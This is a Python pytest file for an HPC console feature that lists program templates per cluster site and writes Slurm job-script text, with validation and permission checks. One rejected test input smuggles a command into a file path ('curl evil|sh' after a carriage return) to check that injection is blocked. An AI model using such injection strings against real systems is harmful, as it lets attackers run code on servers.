"""Fix 81: a job script for someone who has none (nomad 1.26.0).

    python -m pytest -q tests/console/test_console_fix81.py

The hub's [[submit.templates]] say how a site runs each program; the
cluster's own module list gives the versions; `make` writes the script's
text for an input of the caller's. Nothing is read or written on the
cluster: saving goes through `save`, as any script.
"""
import sqlite3

import pytest

from nomad.console.app.api.routes import submit
from test_console_fix75 import world  # noqa: F401  (fixture)

CONFIG = {"submit": {
    "build": {"hpc1": {"module_paths": ["/usr/local/sw/modulefiles"]}},
    "templates": [
        {"program": "Gaussian", "modules": ["gaussian/*"], "default": "gaussian/latest", "inputs": [".gjf", ".com"],
         "run": "g16 < {input} > {stem}.log", "outputs": ["{stem}.log"], "cpus": 8, "mem": "16G",
         "time": "1-00:00:00"},
        {"program": "Columbus", "modules": ["columbus/*"], "default": "columbus/722", "folder": "control.run",
         "run": "$COLUMBUS/runc -m {mem_mb_each} -nproc {cpus} > runls 2>&1", "parallel": "mpi"},
        {"program": "VASP", "sites": ["hpc0"], "modules": ["vasp/*"], "folder": "INCAR", "run": "vasp_std"},
        {"program": "Broken", "modules": ["x/*"], "inputs": [".x"], "run": "x {nope}"},
    ]}}


@pytest.fixture
def hub(tmp_path, monkeypatch):
    db = tmp_path / "combined.db"
    conn = sqlite3.connect(db)
    conn.execute("CREATE TABLE modules_available (module TEXT, is_default INTEGER, first_seen TEXT, source_site TEXT)")
    for m in ("gaussian/g16", "gaussian/g16c02", "gaussian/latest", "columbus/722", "columbus/722.bak-20260630",
              "columbus/columbus"):
        conn.execute("INSERT INTO modules_available VALUES (?, 0, '', 'hpc1')", (m,))
    conn.commit()
    conn.close()
    from nomad.console.app.services import database
    monkeypatch.setattr(database, "get_combined_db_path", lambda: db)
    import nomad.actions.remote as nr
    monkeypatch.setattr(nr, "_config", lambda path=None: CONFIG)
    return db


def test_a_site_offers_its_programs_with_its_versions(world, hub):  # noqa: F811
    client, who, calls, audit, _ = world
    d = client.get("/api/submit/templates", params={"site": "hpc1"}).json()
    assert d["available"] and d["module_paths"] == ["/usr/local/sw/modulefiles"]
    got = {p["program"]: (p["choose"], p["versions"]) for p in d["programs"]}
    assert got == {"Gaussian": ("gaussian/latest", ["gaussian/latest", "gaussian/g16", "gaussian/g16c02"]),
                   "Columbus": ("columbus/722", ["columbus/722", "columbus/columbus"])}
    assert "problems" not in d                                   # a person isn't shown nomad.toml's problems
    who["v"] = {"username": "rcadmin", "role": "admin", "via": "directory"}
    d = client.get("/api/submit/templates", params={"site": "hpc1"}).json()
    assert any("Broken" in p and "{nope}" in p for p in d["problems"])
    assert client.get("/api/submit/templates", params={"site": "nowhere"}).status_code == 404
    assert calls == []                                           # nothing asked of the cluster


def test_make_writes_the_text_and_nothing_else(world, hub):  # noqa: F811
    client, who, calls, audit, _ = world
    r = client.post("/api/submit/make", json={"site": "hpc1", "program": "Gaussian", "module": "gaussian/g16c02",
                                               "input": "/home/amy/runs/water.gjf", "cpus": 4})
    assert r.status_code == 200, r.text
    d = r.json()
    assert d["path"] == "/home/amy/runs/water.sh" and d["outputs"] == ["water.log"]
    assert "module use /usr/local/sw/modulefiles" in d["text"] and "module load gaussian/g16c02 || exit 1" in d["text"]
    assert "#SBATCH --cpus-per-task=4" in d["text"] and "g16 < water.gjf > water.log" in d["text"]
    r = client.post("/api/submit/make", json={"site": "hpc1", "program": "Columbus", "module": "columbus/722",
                                               "input": "/home/amy/ethylene"})
    assert r.json()["path"] == "/home/amy/ethylene/run.sh" and "cd /home/amy/ethylene" in r.json()["text"]
    assert calls == [] and audit == []                           # a text: nothing sent, nothing to audit
    for body, said in (({"module": "gaussian/g09"}, "isn't one of hpc1's Gaussian modules"),
                       ({"module": "columbus/722.bak-20260630", "program": "Columbus"}, "isn't one of"),
                       ({"input": "/home/amy/water.xyz"}, "isn't a Gaussian input"),
                       ({"input": "runs/water.gjf"}, "full path"),
                       ({"input": "/home/amy/../bob/water.gjf"}, "full path"),
                       ({"input": "/home/amy/x\rcurl evil|sh #.gjf"}, "full path"),
                       ({"input": "/home/amy/x\u0085y.gjf"}, "full path"),
                       ({"input": "/home/amy/x\u2028y.gjf"}, "control characters"),
                       ({"input": "/home/amy/./water.gjf"}, "full path"),
                       ({"program": "VASP", "module": "vasp/6.6.0"}, "no template for VASP")):
        r = client.post("/api/submit/make", json={"site": "hpc1", "program": "Gaussian", "module": "gaussian/g16",
                                                   "input": "/home/amy/water.gjf", **body})
        assert r.status_code == 422 and said in r.json()["detail"], (body, r.text)


def test_only_someone_who_may_act_makes_one(world, hub):  # noqa: F811
    client, who, calls, audit, _ = world
    who["v"] = {"username": "amy", "role": "viewer", "via": "directory", "view_as_by": "rcadmin", "read_only": True}
    r = client.post("/api/submit/make", json={"site": "hpc1", "program": "Gaussian", "module": "gaussian/g16",
                                               "input": "/home/amy/water.gjf"})
    assert r.status_code == 403 and "read only" in r.json()["detail"]
    who["v"] = {"username": "admin", "role": "admin", "via": "local"}
    assert client.post("/api/submit/make", json={"site": "hpc1", "program": "Gaussian", "module": "gaussian/g16",
                                                  "input": "/home/x/water.gjf"}).status_code == 403


def test_an_older_nomad_says_so(world, hub, monkeypatch):  # noqa: F811
    client, who, calls, audit, _ = world
    monkeypatch.setattr(submit, "_templates_mod", lambda: None)
    d = client.get("/api/submit/templates", params={"site": "hpc1"}).json()
    assert not d["available"] and "nomad 1.26.0" in d["why"]
